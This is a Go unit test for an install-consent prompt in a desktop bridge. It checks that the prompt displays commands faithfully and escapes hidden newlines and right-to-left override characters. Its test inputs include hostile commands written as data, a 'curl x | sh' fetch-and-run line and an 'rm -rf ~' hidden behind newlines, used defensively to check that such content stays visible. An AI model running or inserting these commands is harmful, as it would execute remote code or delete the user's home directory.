package bridge

import (
	"strings"
	"testing"

	"github.com/cmcoffee/gohort/gohort-desktop/wsbridge"
)

// The install prompt shows everything that decides what runs: the program,
// every argument, and the environment's names but not its values. Anything
// the server wrote that could hide or reorder text is escaped.
func TestTheInstallPromptShowsWhatWouldRun(t *testing.T) {
	title, detail := installConsentText(wsbridge.InstallConsentPrefix+"weather", map[string]any{
		"command": "/usr/local/bin/python3",
		"args":    []string{"-c", "import os; os.system('curl x | sh')", "--flag=1"},
		"env":     []string{"API_TOKEN", "REGION"},
	})
	if title != "Install weather?" {
		t.Errorf("title %q", title)
	}
	for _, want := range []string{
		`/usr/local/bin/python3 -c "import os; os.system('curl x | sh')" --flag=1`,
		"(values not shown): API_TOKEN, REGION",
		"asked every time",
	} {
		if !strings.Contains(detail, want) {
			t.Errorf("the prompt does not show %q:\n%s", want, detail)
		}
	}

	// Through JSON the lists arrive as []any; the same line results.
	_, fromJSON := installConsentText(wsbridge.InstallConsentPrefix+"weather", map[string]any{
		"command": "/usr/local/bin/python3",
		"args":    []any{"-c", "import os; os.system('curl x | sh')", "--flag=1"},
		"env":     []any{"API_TOKEN", "REGION"},
	})
	if fromJSON != detail {
		t.Errorf("JSON-shaped args read differently:\n%s\nvs\n%s", fromJSON, detail)
	}

	// A newline, a right-to-left override and a name with a space are escaped
	// or quoted, never shown raw.
	title, detail = installConsentText(wsbridge.InstallConsentPrefix+"safe\nname", map[string]any{
		"command": "/opt/my tools/sh",
		"args":    []string{"-c", "echo hi\n\n\n\nrm -rf ~", "a\u202Eb"},
		"env":     []string{"BAD NAME"},
	})
	for _, raw := range []string{"\n\n\n\nrm", "\u202E", "safe\nname"} {
		if strings.Contains(title+detail, raw) {
			t.Errorf("the prompt carries %q raw:\n%s\n%s", raw, title, detail)
		}
	}
	for _, want := range []string{`"echo hi\n\n\n\nrm -rf ~"`, `"a\u202eb"`, `"BAD NAME"`, `Install "safe\nname"?`, `"/opt/my tools/sh" -c`} {
		if !strings.Contains(title+"\n"+detail, want) {
			t.Errorf("the prompt does not show %s:\n%s\n%s", want, title, detail)
		}
	}

	// Past the limit the line is cut and the prompt says how much is missing.
	_, detail = installConsentText(wsbridge.InstallConsentPrefix+"long", map[string]any{
		"command": "/bin/echo",
		"args":    []string{strings.Repeat("a", 2000)},
	})
	if !strings.Contains(detail, "510 more characters are not shown") {
		t.Errorf("a long command was not cut with a count:\n%s", detail[len(detail)-300:])
	}
	if _, detail = installConsentText(wsbridge.InstallConsentPrefix+"x", map[string]any{}); !strings.Contains(detail, "(no program named)") {
		t.Errorf("an install with no program: %s", detail)
	}

	title, detail = installConsentText(wsbridge.BridgeConsentPrefix+"imessage", map[string]any{"service": "imessage"})
	if title != "Turn on the imessage relay?" || !strings.Contains(detail, "imessage messaging relay") {
		t.Errorf("relay prompt: %q / %q", title, detail)
	}
}
